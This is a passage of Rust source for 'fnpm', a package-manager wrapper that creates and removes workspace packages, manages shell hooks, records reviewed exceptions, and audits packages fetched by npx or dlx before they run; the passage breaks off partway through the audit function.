    let config = Config::load()?;
    let pm = create_package_manager(
        config.get_package_manager(),
        Some(config.global_cache_path.clone()),
    )?;

    let result = pm.remove(packages);

    // Sync target lockfile if configured
    if result.is_ok() {
        sync_target_lockfile(&config)?;
    }

    result
}

/// `fnpm remove` in workspace packages: from each target that declares the
/// packages, run by the package manager from the member's directory.
fn workspace_remove(
    ws: &Workspace,
    config: &Config,
    targets: &[workspace_deps::Target],
    packages: &[String],
) -> Result<()> {
    let names: Vec<String> = packages
        .iter()
        .map(|p| workspace_deps::split_spec(p).0)
        .collect();
    let declared = |t: &workspace_deps::Target| -> Vec<String> {
        let manifest = fs::read_to_string(t.dir.join("package.json"))
            .ok()
            .and_then(|text| serde_json::from_str::<serde_json::Value>(&text).ok());
        names
            .iter()
            .filter(|name| {
                [
                    "dependencies",
                    "devDependencies",
                    "optionalDependencies",
                    "peerDependencies",
                ]
                .iter()
                .any(|section| {
                    manifest
                        .as_ref()
                        .and_then(|m| m.get(*section))
                        .and_then(|s| s.get(name.as_str()))
                        .is_some()
                })
            })
            .cloned()
            .collect()
    };
    let plan: Vec<(&workspace_deps::Target, Vec<String>)> = targets
        .iter()
        .map(|t| (t, declared(t)))
        .filter(|(_, found)| !found.is_empty())
        .collect();
    if plan.is_empty() {
        return Err(anyhow!(
            "no selected workspace package depends on {}",
            names.join(", ")
        ));
    }
    let pm = create_package_manager(
        config.get_package_manager(),
        Some(config.global_cache_path.clone()),
    )?;
    let _guard = CwdGuard::new()?;
    for (t, found) in plan {
        say!(
            "{} {} from {} ({})",
            "fnpm: removing".cyan().bold(),
            found.join(" "),
            t.name.bright_white(),
            t.path
        );
        if t.path == "." {
            allow_root_changes();
        }
        enter_dir(&t.dir)?;
        pm.remove(found)?;
    }
    enter_dir(&ws.root)?;
    sync_target_lockfile(config)
}

/// Arguments of `fnpm new`.
struct NewArgs {
    dir: String,
    from: Option<String>,
    name: Option<String>,
    with: Vec<String>,
    no_install: bool,
    dry_run: bool,
    args: Vec<String>,
}

#[derive(serde::Serialize)]
struct NewReport {
    schema: &'static str,
    command: &'static str,
    ok: bool,
    #[serde(skip_serializing_if = "Option::is_none")]
    error: Option<String>,
    name: String,
    path: String,
    /// The scaffolder package that ran (`create-vite`), if any.
    #[serde(skip_serializing_if = "Option::is_none")]
    scaffolder: Option<String>,
    linked: Vec<String>,
    /// Lockfiles and node_modules the scaffolder left in the package
    /// (the workspace root owns them), removed.
    removed: Vec<String>,
    installed: bool,
    dry_run: bool,
    warnings: Vec<String>,
    next_steps: Vec<String>,
}

/// `fnpm new <dir>`: add a package to the monorepo, empty or from a
/// `create-*` scaffolder (audited first), named and linked like its
/// siblings, then installed through the supply-chain gate.
fn execute_new(args: NewArgs) -> Result<()> {
    let cwd = std::env::current_dir()?;
    let ws = Workspace::find(&cwd)?.ok_or_else(|| {
        anyhow!("fnpm new adds a package to a monorepo: no workspaces in package.json, pnpm-workspace.yaml or deno.json")
    })?;
    if ws.is_nx() {
        return Err(anyhow!(
            "this is an Nx workspace: its projects are created with an Nx generator, e.g. `npx nx g @nx/js:library {}`; fnpm sees the new project.json right away",
            args.dir
        ));
    }
    let rel = workspace_deps::relative_dir(&ws, &cwd, &args.dir)?;
    let name = args
        .name
        .clone()
        .unwrap_or_else(|| workspace_deps::default_name(&ws, &rel));
    let mut report = NewReport {
        schema: report::SCHEMA,
        command: "new",
        ok: false,
        error: None,
        name: name.clone(),
        path: rel.clone(),
        scaffolder: args.from.as_deref().map(workspace_deps::scaffolder_package),
        linked: Vec::new(),
        removed: Vec::new(),
        installed: false,
        dry_run: args.dry_run,
        warnings: Vec::new(),
        next_steps: Vec::new(),
    };
    let config = workspace_config(&ws);
    let result = create_member(&ws, &config, &cwd, &args, &mut report);
    config::set_project_dir(None);

    report.ok = result.is_ok();
    if let Err(e) = &result {
        report.error = Some(format!("{e:#}"));
    }
    if output::is_json() {
        report.warnings = output::take_warnings();
        match serde_json::to_string_pretty(&report) {
            Ok(json) => println!("{json}"),
            Err(e) => eprintln!("fnpm: could not serialize report: {e}"),
        }
    } else if result.is_ok() {
        for step in &report.next_steps {
            say!("  {} {}", "→".cyan(), step);
        }
    }
    result
}

fn create_member(
    ws: &Workspace,
    config: &Config,
    cwd: &Path,
    args: &NewArgs,
    report: &mut NewReport,
) -> Result<()> {
    let rel = report.path.clone();
    let name = report.name.clone();
    let dir = ws.root.join(&rel);
    let manager = config.get_package_manager().to_string();

    // Everything that can be checked is checked before anything is written.
    if !workspace_deps::is_free(&dir) {
        return Err(anyhow!("{rel} already exists and is not empty"));
    }
    workspace_deps::validate_name(&name)?;
    if let Some(existing) = ws.get(&name) {
        return Err(anyhow!(
            "{name} already exists in {}: choose another --name",
            existing.path
        ));
    }
    if !ws.covers(&rel) {
        return Err(anyhow!(
            "{rel} would not be a workspace package: no pattern in {} includes it ({}). Add one (e.g. \"{}/*\") or create it under a covered directory",
            ws.source.file_name(),
            ws.patterns.join(", "),
            rel.rsplit_once('/').map(|(parent, _)| parent).unwrap_or(rel.as_str())
        ));
    }
    let links = if args.with.is_empty() {
        Vec::new()
    } else {
        let range = workspace_deps::link_range(&manager, manager == "yarn" && is_yarn_classic())?;
        args.with
            .iter()
            .map(|raw| {
                let (dep, spec) = workspace_deps::split_spec(raw);
                if ws.get(&dep).is_none() {
                    return Err(anyhow!("--with {dep}: not a workspace package"));
                }
                Ok((dep, workspace_deps::link_spec(spec.as_deref(), range)?))
            })
            .collect::<Result<Vec<_>>>()?
    };

    let scaffold = report.scaffolder.clone().map(|pkg| {
        let mut full = vec!["dlx".to_string(), pkg.clone(), args.dir.clone()];
        full.extend(args.args.iter().cloned());
        let (tool, mut tool_args) = if manager == "deno" {
            // Like `deno init --npm <x>`: an npm package with the permissions
            // a scaffolder needs to write the new directory.
            let mut run = vec!["run".to_string(), "-A".to_string(), format!("npm:{pkg}")];
            run.extend(full.into_iter().skip(2));
            ("deno".to_string(), run)
        } else {
            exec_intercept::resolve_dlx(&manager, &full, manager == "yarn" && is_yarn_classic())
        };
        if tool == "npx" {
            // Audited just before it runs: npx need not ask again.
            tool_args.insert(0, "--yes".to_string());
        }
        (pkg, tool, tool_args)
    });

    if args.dry_run {
        let how = match &scaffold {
            Some((_, tool, tool_args)) => format!("run `{tool} {}`", tool_args.join(" ")),
            None => "write a package.json".to_string(),
        };
        say!(
            "{} --dry-run: would {how} in {rel} as {name}{}{}",
            "ℹ️ ".cyan(),
            if links.is_empty() {
                String::new()
            } else {
                format!(
                    ", linked to {}",
                    links
                        .iter()
                        .map(|(n, _)| n.as_str())
                        .collect::<Vec<_>>()
                        .join(", ")
                )
            },
            if args.no_install {
                ""
            } else {
                ", then install"
            }
        );
        return Ok(());
    }

    match &scaffold {
        Some((pkg, tool, tool_args)) => {
            say!(
                "{} {} for {}",
                "fnpm: scaffolding with".cyan().bold(),
                pkg.bright_white(),
                rel
            );
            match exec_intercept::plan(tool, tool_args) {
                Some(plan) => {
                    let audit_manager = exec_intercept::audit_manager(tool, &manager);
                    let shown = format!("fnpm new {} --from {}", args.dir, pkg);
                    audit_exec_plan(config, &audit_manager, &plan, &shown)?;
                }
                None => output::warn(format!(
                    "could not tell what {tool} will fetch; it was not audited"
                )),
            }
            let binary = exec_intercept::find_real_binary(tool)
                .unwrap_or_else(|_| std::path::PathBuf::from(tool));
            let status = Command::new(binary)
                .args(tool_args)
                .current_dir(cwd)
                .stdout(output::child_stdout())
                .env_remove("FNPM_BYPASS_CLI")
                .status()
                .map_err(|e| anyhow!("cannot run {tool}: {e}"))?;
            if !status.success() {
                return Err(anyhow!("{pkg} failed ({status})"));
            }
            if !dir.join("package.json").is_file() {
                return Err(anyhow!(
                    "{pkg} did not create {rel}/package.json; pass its own arguments after --"
                ));
            }
            for leftover in workspace_deps::MEMBER_LEFTOVERS {
                let path = dir.join(leftover);
                let removed = if path.is_dir() {
                    fs::remove_dir_all(&path).is_ok()
                } else {
                    path.is_file() && fs::remove_file(&path).is_ok()
                };
                if removed {
                    report.removed.push(leftover.to_string());
                }
            }
            if !report.removed.is_empty() {
                say!(
                    "{} {} from {} (the workspace root installs)",
                    "fnpm: removed".cyan().bold(),
                    report.removed.join(", "),
                    rel
                );
            }
            workspace_deps::write_name(&dir.join("package.json"), &name)?;
        }
        None => {
            fs::create_dir_all(&dir)?;
            let manifest = serde_json::json!({
                "name": name,
                "version": "0.0.0",
                "private": true,
            });
            fs::write(
                dir.join("package.json"),
                format!("{}\n", serde_json::to_string_pretty(&manifest)?),
            )?;
        }
    }
    say!(
        "{} {} in {}",
        "fnpm: created".green().bold(),
        name.bright_white(),
        rel
    );

    if !links.is_empty() {
        report.linked =
            workspace_deps::write_dependencies(&dir.join("package.json"), "dependencies", &links)?;
        say!(
            "{} {} → {}",
            "fnpm: linked".cyan().bold(),
            name.bright_white(),
            report.linked.join(", ")
        );
    }

    if args.no_install {
        report
            .next_steps
            .push("Run `fnpm install` at the workspace root to link the new package.".to_string());
    } else {
        let _guard = CwdGuard::new()?;
        enter_dir(&ws.root)?;
        let pm = create_package_manager(&manager, Some(config.global_cache_path.clone()))?;
        pm.install(None)?;
        sync_target_lockfile(config)?;
        report.installed = true;
    }
    report.next_steps.push(format!(
        "fnpm graph --filter {name}... shows it and what it depends on"
    ));
    Ok(())
}

fn execute_cache() -> Result<()> {
    let config = Config::load()?;
    let pm = config.get_package_manager();

    if pm != "npm" {
        println!("{}", "Cache command is only available for npm".yellow());
        return Ok(());
    }

    let cache_path = std::path::Path::new(&config.global_cache_path);
    if !cache_path.exists() {
        println!("{}", "Cache directory does not exist".yellow());
        return Ok(());
    }

    let node_modules_path = cache_path.join("node_modules");
    if !node_modules_path.exists() {
        println!("{}", "No packages in cache".yellow());
        return Ok(());
    }

    // List all packages in cache
    let mut packages = Vec::new();
    for entry in fs::read_dir(node_modules_path)? {
        let entry = entry?;
        let file_name = entry.file_name();
        let name = file_name.to_string_lossy();
        if !name.starts_with('.') {
            packages.push(name.to_string());
        }
    }

    if packages.is_empty() {
        println!("{}", "No packages in cache".yellow());
    } else {
        println!("{}", "Cached packages:".green());
        for package in packages {
            println!("  {}", package);
        }
    }

    Ok(())
}

fn execute_run(script: Option<String>) -> Result<()> {
    let config = Config::load()?;
    let pm = create_package_manager(
        config.get_package_manager(),
        Some(config.global_cache_path.clone()),
    )?;

    // Read package.json
    let package_json = fs::read_to_string("package.json")?;
    let package_data: serde_json::Value = serde_json::from_str(&package_json)?;

    // Get scripts section
    let scripts = package_data
        .get("scripts")
        .and_then(|s| s.as_object())
        .ok_or_else(|| anyhow!("No scripts found in package.json"))?;

    match script {
        Some(script_name) => {
            // Run specific script
            if !scripts.contains_key(&script_name) {
                return Err(anyhow!(
                    "Script '{}' not found in package.json",
                    script_name
                ));
            }

            // Use the package manager wrapper to run the script
            pm.run(script_name)?;
        }
        None => {
            // List available scripts
            println!("{}", "Available scripts:".green());
            for (name, cmd) in scripts {
                println!("  {} {}", name.bright_cyan(), cmd.as_str().unwrap_or(""));
            }
        }
    }

    Ok(())
}

fn execute_list(package: Option<String>) -> Result<()> {
    let config = Config::load()?;
    let pm = create_package_manager(
        config.get_package_manager(),
        Some(config.global_cache_path.clone()),
    )?;
    pm.list(package)
}

fn execute_update(package: Option<String>) -> Result<()> {
    let config = Config::load()?;
    let pm = create_package_manager(
        config.get_package_manager(),
        Some(config.global_cache_path.clone()),
    )?;
    pm.update(package)
}

fn execute_clean() -> Result<()> {
    let config = Config::load()?;
    let pm = create_package_manager(
        config.get_package_manager(),
        Some(config.global_cache_path.clone()),
    )?;
    pm.clean()
}

fn execute_hooks(action: Option<HookAction>) -> Result<()> {
    let config = Config::load()
        .map_err(|_| anyhow!("No FNPM configuration found. Run 'fnpm setup' first."))?;

    let hook_manager = HookManager::new(config.get_package_manager().to_string())?;

    match action {
        Some(HookAction::Create) | None => {
            hook_manager.create_hooks()?;
        }
        Some(HookAction::Remove) => {
            hook_manager.remove_hooks()?;
        }
        Some(HookAction::Status) => {
            show_hook_status(&config)?;
        }
    }

    Ok(())
}

fn execute_source() -> Result<()> {
    use std::path::Path;

    // Check if config exists
    let config_path = Path::new(".fnpm/config.json");
    if !config_path.exists() {
        // Silently exit if no config found
        return Ok(());
    }

    // Load config to get package manager name
    let config = Config::load()?;
    let package_manager = config.get_package_manager();

    // Check if hooks exist and are up to date
    let setup_path = Path::new(".fnpm/setup.sh");
    let hook_path_str = format!(".fnpm/{}", package_manager);
    let hook_path = Path::new(&hook_path_str);

    // Create or update hooks if they don't exist or are outdated
    let executors_missing = exec_intercept::EXECUTORS
        .iter()
        .map(|tool| {
            if cfg!(windows) {
                format!("{tool}.bat")
            } else {
                tool.to_string()
            }
        })
        .any(|file| !Path::new(".fnpm").join(file).exists());
    if !setup_path.exists()
        || !hook_path.exists()
        || executors_missing
        || hooks_need_update(hook_path)?
    {
        // Create hooks silently (suppress output)
        let hook_manager = HookManager::new(package_manager.to_string())?;
        hook_manager.create_hooks_silent()?;
    }

    // Print the shell commands that should be executed
    // This will be eval'd by the shell wrapper
    println!("export PATH=\".fnpm:$PATH\"");

    // Source aliases if they exist
    let aliases_path = Path::new(".fnpm/aliases.sh");
    if aliases_path.exists() {
        println!("source .fnpm/aliases.sh");
    }

    println!("echo '✅ FNPM hooks activated for {}'", package_manager);
    println!("echo '💡 Add \"eval \\\"$(fnpm source)\\\"\" to your shell profile for permanent activation'");

    Ok(())
}

fn hooks_need_update(hook_path: &std::path::Path) -> Result<bool> {
    use std::fs;

    // Hooks from older fnpm versions lack the current version marker
    // (e.g. no executor interception) and are regenerated.
    if let Ok(content) = fs::read_to_string(hook_path) {
        return Ok(!content.contains(hooks::HOOK_VERSION_MARKER));
    }

    // If we can't read the file, assume it needs updating
    Ok(true)
}

fn show_hook_status(config: &Config) -> Result<()> {
    let pm = config.get_package_manager();
    println!("{}", "FNPM Hook Status".yellow().bold());
    println!("{}: {}", "Package Manager".cyan(), pm.bright_white());

    let fnpm_dir = std::path::Path::new(".fnpm");
    if !fnpm_dir.exists() {
        println!("{}: {}", "Status".cyan(), "No hooks directory found".red());
        println!("{}", "Run 'fnpm hooks create' to set up hooks".yellow());
        return Ok(());
    }

    // Check for hook files
    let mut hook_files = if cfg!(windows) {
        vec![format!(".fnpm/{}.bat", pm), format!(".fnpm/{}.ps1", pm)]
    } else {
        vec![
            format!(".fnpm/{}", pm),
            ".fnpm/aliases.sh".to_string(),
            ".fnpm/setup.sh".to_string(),
        ]
    };
    for tool in exec_intercept::EXECUTORS {
        hook_files.push(if cfg!(windows) {
            format!(".fnpm/{tool}.bat")
        } else {
            format!(".fnpm/{tool}")
        });
    }

    let mut hooks_exist = false;
    for file in &hook_files {
        let path = std::path::Path::new(file);
        if path.exists() {
            hooks_exist = true;
            println!(
                "{}: {} {}",
                "Hook File".cyan(),
                file.bright_white(),
                "✓".green()
            );
        } else {
            println!(
                "{}: {} {}",
                "Hook File".cyan(),
                file.bright_white(),
                "✗".red()
            );
        }
    }

    if hooks_exist {
        println!("\n{}", "Setup Instructions:".yellow().bold());
        if cfg!(windows) {
            println!(
                "  {}",
                "Add .fnpm to your PATH or run .fnpm/setup.ps1".bright_white()
            );
        } else {
            println!("  {}", "source .fnpm/setup.sh".bright_white());
        }
        println!("\n{}", "Test the hooks:".yellow().bold());
        println!(
            "  {} {} some-package",
            pm.bright_white(),
            "add".bright_white()
        );
    } else {
        println!(
            "{}: {}",
            "Status".cyan(),
            "Hooks not properly configured".red()
        );
        println!("{}", "Run 'fnpm hooks create' to set up hooks".yellow());
    }

    Ok(())
}

/// Parse `add` arguments received from a shell hook (`npm install -D foo`).
/// Flags are dropped from the package list, including the value that
/// follows `--save-report`. Workspace flags keep their meaning for
/// `manager`: `--filter web` (pnpm, bun), `-w web` / `--workspace web`
/// (npm), `-w` / `--workspace-root` (pnpm), so `web` is never mistaken for
/// a package to install.
fn parse_bypass_add_args(args: &[String], manager: &str) -> (Vec<String>, AddOptions) {
    let mut opts = AddOptions::default();
    let mut packages = Vec::new();
    let mut iter = args.iter();
    let npm_workspace = |value: &str| -> String {
        // npm takes a workspace name or directory.
        if !value.starts_with('@') && (value.contains('/') || value.starts_with('.')) {
            format!("./{}", value.trim_start_matches("./"))
        } else {
            value.to_string()
        }
    };
    while let Some(arg) = iter.next() {
        if let Some(value) = arg.strip_prefix("--filter=") {
            opts.filter.push(value.to_string());
            continue;
        }
        if let Some(value) = arg.strip_prefix("--workspace=") {
            opts.filter.push(npm_workspace(value));
            continue;
        }
        match arg.as_str() {
            "--filter" | "-F" => opts.filter.extend(iter.next().cloned()),
            "-w" | "--workspace" if manager == "npm" => {
                opts.filter.extend(iter.next().map(|v| npm_workspace(v)))
            }
            "-w" | "--workspace-root" => opts.workspace_root = true,
            "-D" | "--save-dev" => opts.dev = true,
            "-g" | "--global" => opts.global = true,
            "--no-audit" => opts.no_audit = true,
            "--full-report" => opts.full_report = true,
            "--adapter" => opts.adapter = true,
            "--dry-run" => opts.dry_run = true,
            "--save-report" => opts.save_report = iter.next().cloned(),
            "--max-risk" => {
                if let Some(level) = iter.next().and_then(|l| l.parse().ok()) {
                    opts.max_risk = level;
                }
            }
            flag if flag.starts_with('-') => {}
            package => packages.push(package.to_string()),
        }
    }
    (packages, opts)
}

/// Split `name@version` / `@scope/name@version` into its parts.
fn split_name_version(spec: &str) -> (String, Option<String>) {
    let (scope, rest) = match spec.strip_prefix('@') {
        Some(rest) => ("@", rest),
        None => ("", spec),
    };
    match rest.split_once('@') {
        Some((name, version)) if !version.is_empty() => {
            (format!("{scope}{name}"), Some(version.to_string()))
        }
        _ => (spec.trim_end_matches('@').to_string(), None),
    }
}

/// `fnpm allow`: record, list or remove reviewed exceptions.
fn execute_allow(
    package: Option<String>,
    reason: Option<String>,
    any_version: bool,
    list: bool,
    remove: bool,
) -> Result<()> {
    let mut config = Config::load()?;

    let Some(spec) = package.filter(|_| !list) else {
        if output::is_json() {
            let doc = serde_json::json!({
                "schema": report::SCHEMA,
                "command": "allow",
                "ok": true,
                "allow": config.get_allow(),
            });
            println!("{}", serde_json::to_string_pretty(&doc)?);
        } else if config.get_allow().is_empty() {
            say!(
                "No reviewed exceptions. Add one with: fnpm allow <pkg>@<version> --reason \"...\""
            );
        } else {
            say!("{}", "Reviewed exceptions (.fnpm/config.json):".bold());
            for e in config.get_allow() {
                say!(
                    "  • {}@{}  {}",
                    e.package.bright_white(),
                    e.version.as_deref().unwrap_or("*"),
                    e.reason.bright_black()
                );
            }
        }
        return Ok(());
    };

    let (name, version) = split_name_version(&spec);

    if remove {
        let removed = config.remove_allow(&name, version.as_deref());
        if removed == 0 {
            return Err(anyhow!("no exception recorded for {spec}"));
        }
        config.save()?;
        if output::is_json() {
            let doc = serde_json::json!({
                "schema": report::SCHEMA, "command": "allow", "ok": true,
                "removed": removed, "allow": config.get_allow(),
            });
            println!("{}", serde_json::to_string_pretty(&doc)?);
        } else {
            say!(
                "{} removed {} exception(s) for {}",
                "✓".green(),
                removed,
                spec
            );
        }
        return Ok(());
    }

    let reason = reason
        .map(|r| r.trim().to_string())
        .filter(|r| !r.is_empty())
        .ok_or_else(|| {
            anyhow!("--reason is required: say why the findings are acceptable, e.g. --reason \"regex.exec(), not child_process\"")
        })?;

    match &version {
        Some(v) if !release_age::is_exact_version(v) => {
            return Err(anyhow!(
                "'{v}' is not an exact version: allow the version you reviewed, e.g. {name}@1.2.3"
            ));
        }
        None if !any_version => {
            return Err(anyhow!(
                "pin the reviewed version (e.g. {name}@1.2.3) so a new release is reviewed again, or pass --any-version"
            ));
        }
        _ => {}
    }

    let entry = config::AllowEntry {
        package: name,
        version: if any_version { None } else { version },
        reason,
        added_at: chrono::Utc::now().to_rfc3339_opts(chrono::SecondsFormat::Secs, true),
    };
    config.add_allow(entry.clone());
    config.save()?;

    if output::is_json() {
        let doc = serde_json::json!({
            "schema": report::SCHEMA, "command": "allow", "ok": true,
            "added": entry, "allow": config.get_allow(),
        });
        println!("{}", serde_json::to_string_pretty(&doc)?);
    } else {
        say!(
            "{} {}@{} allowed: {}",
            "✓".green(),
            entry.package.bright_white(),
            entry.version.as_deref().unwrap_or("*"),
            entry.reason.bright_black()
        );
    }
    Ok(())
}

fn execute_bypass_mode() -> Result<()> {
    let args: Vec<String> = std::env::args().collect();
    if args.len() < 2 {
        return Err(anyhow!("No command provided in bypass mode"));
    }

    // Executor hooks (npx, pnpx, bunx, dx, `pnpm dlx`...) work without
    // `fnpm setup`: they fall back to the default protections.
    if args[1] == "intercept" {
        return execute_intercept(&args[2..]);
    }

    // Inside a workspace member, the hooks use the root's setup.
    let config = match Config::load() {
        Ok(config) => config,
        Err(e) => {
            let root = std::env::current_dir()
                .ok()
                .and_then(|cwd| Workspace::find(&cwd).ok().flatten())
                .map(|ws| ws.root);
            match root.and_then(|root| Config::load_from(&root).ok().map(|c| (c, root))) {
                Some((config, root)) => {
                    config::set_project_dir(Some(root));
                    config
                }
                None => return Err(e),
            }
        }
    };
    let pm = create_package_manager(
        config.get_package_manager(),
        Some(config.global_cache_path.clone()),
    )?;

    let result = match args[1].as_str() {
        "install" => {
            let package = args.get(2).cloned().unwrap_or_default();
            execute_install(package)
        }
        "add" => {
            if args.len() < 3 {
                return Err(anyhow!("Package name required for add command"));
            }
            let (clean_packages, opts) =
                parse_bypass_add_args(&args[2..], config.get_package_manager());
            execute_add(clean_packages, opts)
        }
        "remove" => {
            if args.len() < 3 {
                return Err(anyhow!("Package name required for remove command"));
            }
            let packages = args[2..].to_vec();
            let res = pm.remove(packages);
            if res.is_ok() {
                sync_target_lockfile(&config)?;
            }
            res
        }
        "run" => {
            if args.len() < 3 {
                return Err(anyhow!("Script name required for run command"));
            }
            pm.run(args[2].clone())
        }
        "list" => {
            let package = if args.len() > 2 {
                Some(args[2].clone())
            } else {
                None
            };
            pm.list(package)
        }
        "update" => {
            let package = if args.len() > 2 {
                Some(args[2].clone())
            } else {
                None
            };
            pm.update(package)
        }
        "clean" => pm.clean(),
        "cache" => execute_cache(),
        "dlx" => {
            if args.len() < 3 {
                return Err(anyhow!("Command required for dlx command"));
            }
            let command = args[2].clone();
            let command_args = if args.len() > 3 {
                args[3..].to_vec()
            } else {
                vec![]
            };
            audit_dlx(&config, &command, &command_args)?;
            pm.execute(command, command_args)
        }
        _ => Err(anyhow!("Unsupported command: {}", args[1])),
    };

    result
}

fn execute_command(command: String, args: Vec<String>) -> Result<()> {
    let config = Config::load()?;
    let pm = create_package_manager(
        config.get_package_manager(),
        Some(config.global_cache_path.clone()),
    )?;
    audit_dlx(&config, &command, &args)?;
    pm.execute(command, args)
}

/// `fnpm dlx <command> <args>`: audit what the manager's executor will fetch.
fn audit_dlx(config: &Config, command: &str, args: &[String]) -> Result<()> {
    let configured = config.get_package_manager();
    let (tool, tool_args) = exec_intercept::dlx_invocation(configured, command, args);
    match exec_intercept::plan(&tool, &tool_args) {
        Some(plan) => {
            let manager = exec_intercept::audit_manager(&tool, configured);
            let shown = std::iter::once(format!("fnpm dlx {command}"))
                .chain(args.iter().cloned())
                .collect::<Vec<_>>()
                .join(" ");
            audit_exec_plan(config, &manager, &plan, &shown)
        }
        None => Ok(()),
    }
}

/// A hooked executor: `fnpm intercept <tool> <args...>` (from `.fnpm/npx`,
/// `.fnpm/bunx`, or the `dlx`/`exec`/`x` branches of a package manager hook).
/// Audits what the invocation will fetch, then runs the real tool with the
/// arguments unchanged and exits with its status.
fn execute_intercept(args: &[String]) -> Result<()> {
    let (tool, tool_args) = args
        .split_first()
        .ok_or_else(|| anyhow!("intercept: no tool given"))?;
    let yarn_classic =
        tool == "yarn" && tool_args.first().map(String::as_str) == Some("dlx") && is_yarn_classic();
    let (tool, tool_args) = exec_intercept::resolve_dlx(tool, tool_args, yarn_classic);
    let (tool, tool_args) = (tool.as_str(), tool_args.as_slice());
    let real = exec_intercept::find_real_binary(tool)?;

    // FNPM_HOOK_ACTIVE: fnpm itself started this executor (`fnpm dlx`)
    // and has already audited it.
    let already_audited = std::env::var("FNPM_HOOK_ACTIVE").is_ok_and(|v| v == "1");
    if !already_audited {
        if let Some(plan) = exec_intercept::plan(tool, tool_args) {
            let config = Config::load_or_default();
            let manager = exec_intercept::audit_manager(tool, config.get_package_manager());
            let shown = std::iter::once(tool.to_string())
                .chain(tool_args.iter().cloned())
                .collect::<Vec<_>>()
                .join(" ");
            audit_exec_plan(&config, &manager, &plan, &shown)?;
        }
    }

    // The real tool needs no FNPM_HOOK_ACTIVE: it is found by absolute path,
    // and package managers it starts in turn (`shadcn` running `pnpm add`)
    // must still go through their hooks instead of failing on recursion.
    let mut cmd = Command::new(&real);
    cmd.args(tool_args).env_remove("FNPM_BYPASS_CLI");
    run_replacing_process(cmd)
}

/// Yarn 1 has no `dlx`; fnpm runs `npx` for it instead.
fn is_yarn_classic() -> bool {
    exec_intercept::find_real_binary("yarn")
        .ok()
        .and_then(|yarn| Command::new(yarn).arg("--version").output().ok())
        .map(|out| {
            String::from_utf8_lossy(&out.stdout)
                .trim()
                .starts_with("1.")
        })
        .unwrap_or(false)
}

/// Hand the terminal to `cmd`: exec on Unix (signals and exit status go
/// straight to the caller), wait-and-exit elsewhere.
fn run_replacing_process(mut cmd: Command) -> Result<()> {
    #[cfg(unix)]
    {
        use std::os::unix::process::CommandExt;
        let err = cmd.exec();
        Err(anyhow!("failed to run {:?}: {err}", cmd.get_program()))
    }
    #[cfg(not(unix))]
    {
        let status = cmd.status()?;
        std::process::exit(status.code().unwrap_or(output::EXIT_ERROR));
    }
}

/// Audit the packages an executor will fetch, with the same policy as
/// `fnpm add`: release age, sandbox scan of the dependency tree, risk
/// threshold. `manager` runs the sandbox install; `command` is what the user
/// typed, shown in the audit view.
fn audit_exec_plan(
    config: &Config,
    manager: &str,
    plan: &exec_intercept::ExecPlan,
    command: &str,
) -> Result<()> {
    use ui::{AuditView, StepState};

    if !config.is_security_audit_enabled() {
        return Ok(());
    }

    if !plan.remote.is_empty() {
        let specs = plan.remote.join(", ");
        if config.is_block_exotic_subdeps() {
            return Err(output::blocked(format!(
                "refusing to run {specs}: git, URL and tarball packages cannot be audited (block_exotic_subdeps). Publish or pin it to the registry, or disable the protection in .fnpm/config.json."
            )));
        }
        output::warn(format!(
            "{specs} is not from the registry and was not audited"
        ));
    }
    for spec in &plan.jsr {
        output::warn(format!("{spec} comes from JSR and was not audited by fnpm"));
    }

    let root = exec_intercept::project_root(&std::env::current_dir()?);
    let (local, packages): (Vec<String>, Vec<String>) =
        plan.packages.iter().cloned().partition(|spec| {
            plan.prefers_local && exec_intercept::is_installed_locally(spec, &root)
        });
    if packages.is_empty() {
        if !local.is_empty() {
            ui::note(&format!(
                "{} is installed in this project: running it, nothing to download",
                local.join(", ")
            ));
        }
        return Ok(());
    }

    let interactive = output::is_interactive();
    let view = AuditView::start(command, &["Release age", "Dependency audit", "Risk policy"]);

    // 1. minimum_release_age, resolved the way the executor will resolve it.
    view.running(0, format!("checking {}", packages.join(", ")));
    let warnings_before = output::warning_count();
    if let Err(e) = package_manager::check_executor_release_age(config, &packages) {
        view.done(0, StepState::Fail, "published too recently");
        view.blocked(
            "Blocked: release too new",
            &[],
            &[
                format!("{e}"),
                "nothing was downloaded or run · exit 2".to_string(),
            ],
        );
        output::mark_block_shown();
        return Err(e);
    }
    let min_age = config.get_minimum_release_age_minutes();
    if min_age == 0 {
        view.done(0, StepState::Ok, "minimum_release_age is off");
    } else if output::warning_count() > warnings_before {
        // The registry did not answer for some package (warning above).
        view.done(0, StepState::Warn, "could not verify the release date");
    } else {
        view.done(
            0,
            StepState::Ok,
            format!(
                "{} · older than {}",
                packages.join(", "),
                human_minutes(min_age)
            ),
        );
    }

    // 2. Install each package with its dependencies in a sandbox (scripts
    //    off) and scan them. The newest matching version is audited: it is
    //    the one the executor runs.
    let scanner = SecurityScanner::new(manager.to_string())?;
    let depth = config.get_transitive_scan_depth();
    let mut audits: Vec<PackageAudit> = Vec::new();
    for package in &packages {
        view.running(1, format!("installing {package} in a sandbox, scripts off"));
        let scanned =
            scanner.scan_transitive_with_progress(package, depth, &mut |event| match event {
                security::ScanEvent::Scanning {
                    package, scanned, ..
                } => {
                    view.running(1, format!("{} scanned · {package}", audits.len() + scanned));
                }
                security::ScanEvent::Warning(message) => output::warn(message),
            });
        match scanned {
            Ok(result) => audits.extend(result.package_audits.into_values()),
            Err(e) => {
                view.done(1, StepState::Fail, format!("could not audit {package}"));
                let reason = format!("{e:#}");
                if interactive {
                    view.pause();
                    let proceed = inquire::Confirm::new(&format!(
                        "fnpm could not audit {package}. Run {command} anyway?"
                    ))
                    .with_default(false)
                    .with_help_message(&cut_line(&reason, 100))
                    .prompt()
                    .map_err(|e| anyhow!(e))?;
                    if !proceed {
                        return Err(anyhow!("Installation cancelled by user"));
                    }
                    return Ok(());
                }
                view.blocked(
                    &format!("Blocked: could not audit {package}"),
                    &[],
                    &[
                        cut_line(&reason, 64),
                        "nothing was downloaded or run · exit 2".to_string(),
                    ],
                );
                output::mark_block_shown();
                return Err(output::blocked(format!(
                    "could not audit {package}: {reason}. Refusing to run unaudited code without a prompt."
                )));
            }
        }
    }
    let with_scripts = audits
        .iter()
        .filter(|a| a.preinstall.is_some() || a.install.is_some() || a.postinstall.is_some())
        .count();
    view.done(
        1,
        StepState::Ok,
        format!(
            "{} packages scanned · {with_scripts} with install scripts",
            audits.len()
        ),
    );

    // 3. Risk policy, with reviewed exceptions from `fnpm allow`.
    let max_risk = RiskLevel::Low;
    let blocking = report::blocking_packages(audits.iter(), max_risk, config);
    let worst = audits
        .iter()
        .map(|a| a.risk_level)
        .max()
        .unwrap_or(RiskLevel::Safe);
    if blocking.is_empty() {
